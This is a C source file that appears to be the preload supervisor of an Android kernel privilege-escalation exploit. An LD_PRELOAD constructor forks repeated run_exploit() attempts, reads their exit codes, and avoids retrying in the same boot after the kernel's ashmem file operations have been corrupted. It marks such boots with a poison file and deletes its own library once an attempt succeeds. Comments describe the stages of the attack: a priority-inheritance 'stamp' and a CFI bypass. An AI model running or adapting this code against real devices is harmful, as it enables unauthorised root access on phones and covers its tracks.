#include "common.h"

#include <time.h>

#define DEFAULT_EXPLOIT_ATTEMPTS 16

static int env_int(const char *name, int fallback, int min, int max) {
  const char *value = getenv(name);
  if (!value || !*value) {
    return fallback;
  }

  char *end = NULL;
  errno = 0;
  long parsed = strtol(value, &end, 0);
  if (errno || end == value || *end || parsed < min || parsed > max) {
    return fallback;
  }
  return (int)parsed;
}

/* A failed CFI stage that could not restore ashmem_misc.fops poisons this
 * boot: opening /dev/ashmem now captures f_op == NULL and closing it later
 * dies in filp_close (CFI failure -> blackbox reboot).  Record the boot_id so
 * a re-run in the same boot refuses to start; a reboot clears it. */
#define POISON_PATH "/data/local/tmp/.cve_miscfops_poison"

static int read_boot_id(char *out, size_t cap) {
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, out, cap - 1);
  close(fd);
  if (n <= 0) return 0;
  out[n] = 0;
  return 1;
}

static int poison_same_boot(void) {
  char cur[64] = {0}, saved[64] = {0};
  if (!read_boot_id(cur, sizeof(cur))) return 0;
  int fd = open(POISON_PATH, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, saved, sizeof(saved) - 1);
  close(fd);
  if (n <= 0) return 0;
  saved[n] = 0;
  return strncmp(cur, saved, sizeof(saved)) == 0;
}

static void poison_mark(void) {
  char cur[64] = {0};
  if (!read_boot_id(cur, sizeof(cur))) return;
  int fd = open(POISON_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
  if (fd < 0) return;
  ssize_t w = write(fd, cur, strlen(cur));
  (void)w;
  close(fd);
}

__attribute__((constructor)) static void load(void) {
  static int started;
  if (started) {
    return;
  }
  started = 1;
  set_unbuffer();
  open_log();
  
  if (poison_same_boot()) {
    pr_error("previous attempt left ashmem_misc.fops patched in THIS boot; "
             "reboot before running the exploit again\n");
    _exit(1);
  }
  int max_attempts = env_int(
      "EXPLOIT_ATTEMPTS", DEFAULT_EXPLOIT_ATTEMPTS, 1, 64);
  int slide_only = getenv("SLIDE_ONLY") != NULL;
  if (slide_only) {
    max_attempts = 1;
  }

  char self_preload[256] = {0};
  const char *lp = getenv("LD_PRELOAD");
  if (lp && strncmp(lp, "/data/local/tmp/", 16) == 0 && !strchr(lp, ':') && !strchr(lp, ' ')) {
    snprintf(self_preload, sizeof(self_preload), "%s", lp);
  }
  unsetenv("LD_PRELOAD");
  char *argv[] = {"preload.so", NULL};

  pr_success("preload supervisor pid=%d attempts=%d\n",
             getpid(), max_attempts);

  struct timespec t0;
  clock_gettime(CLOCK_MONOTONIC, &t0);
  int ran = 0;
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    ran = attempt;
    pid_t child = SYSCHK(fork());
    if (child == 0) {
      pr_success("exploit attempt=%d/%d pid=%d\n",
                 attempt, max_attempts, getpid());
      _exit(run_exploit(1, argv));
    }

    int status = 0;
    pid_t waited;
    do {
      waited = waitpid(child, &status, 0);
    } while (waited < 0 && errno == EINTR);
    if (waited < 0) {
      /* A reaped/ESRCH child leaves status meaningless: never treat it as
       * success.  Stop this boot instead of misclassifying it. */
      pr_warning("waitpid attempt=%d pid=%d errno=%d; stopping\n",
                 attempt, child, errno);
      break;
    }
    if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
      struct timespec t1;
      clock_gettime(CLOCK_MONOTONIC, &t1);
      long ms = (t1.tv_sec - t0.tv_sec) * 1000 +
                (t1.tv_nsec - t0.tv_nsec) / 1000000;
      pr_success("exploit completed attempt=%d/%d elapsed_ms=%ld\n",
                 attempt, max_attempts, ms);
      if (self_preload[0] && !slide_only) {
        unlink(self_preload);
      }
      return;
    }
    if (WIFEXITED(status) && WEXITSTATUS(status) == 2) {
      /* Stamp/trigger never produced a usable chain.  Retrying in this boot
       * can walk the half-built PI state and panic (rt_mutex_adjust_prio_
       * chain), so stop here and let the caller reboot first. */
      pr_warning("stamp/PI stage failed; not retrying in this boot "
                 "(reboot before the next attempt)\n");
      break;
    }
    if (WIFEXITED(status) && WEXITSTATUS(status) == 3) {
      /* CFI failed and ashmem_misc.fops could not be restored.  A new
       * attempt would open /dev/ashmem with f_op == NULL and any close()
       * later dies in filp_close (CFI failure -> blackbox reboot). */
      pr_warning("CFI failed and misc_fops restore failed; not retrying in "
                 "this boot (reboot first)\n");
      poison_mark();
      break;
    }

    if (WIFSIGNALED(status)) {
      pr_warning("exploit attempt=%d/%d terminated signal=%d\n",
                 attempt, max_attempts, WTERMSIG(status));
    } else {
      pr_warning("exploit attempt=%d/%d failed status=%d\n",
                 attempt, max_attempts,
                 WIFEXITED(status) ? WEXITSTATUS(status) : status);
    }
  }

  pr_error("exploit failed after %d attempt(s)\n", ran);
  _exit(1);
}
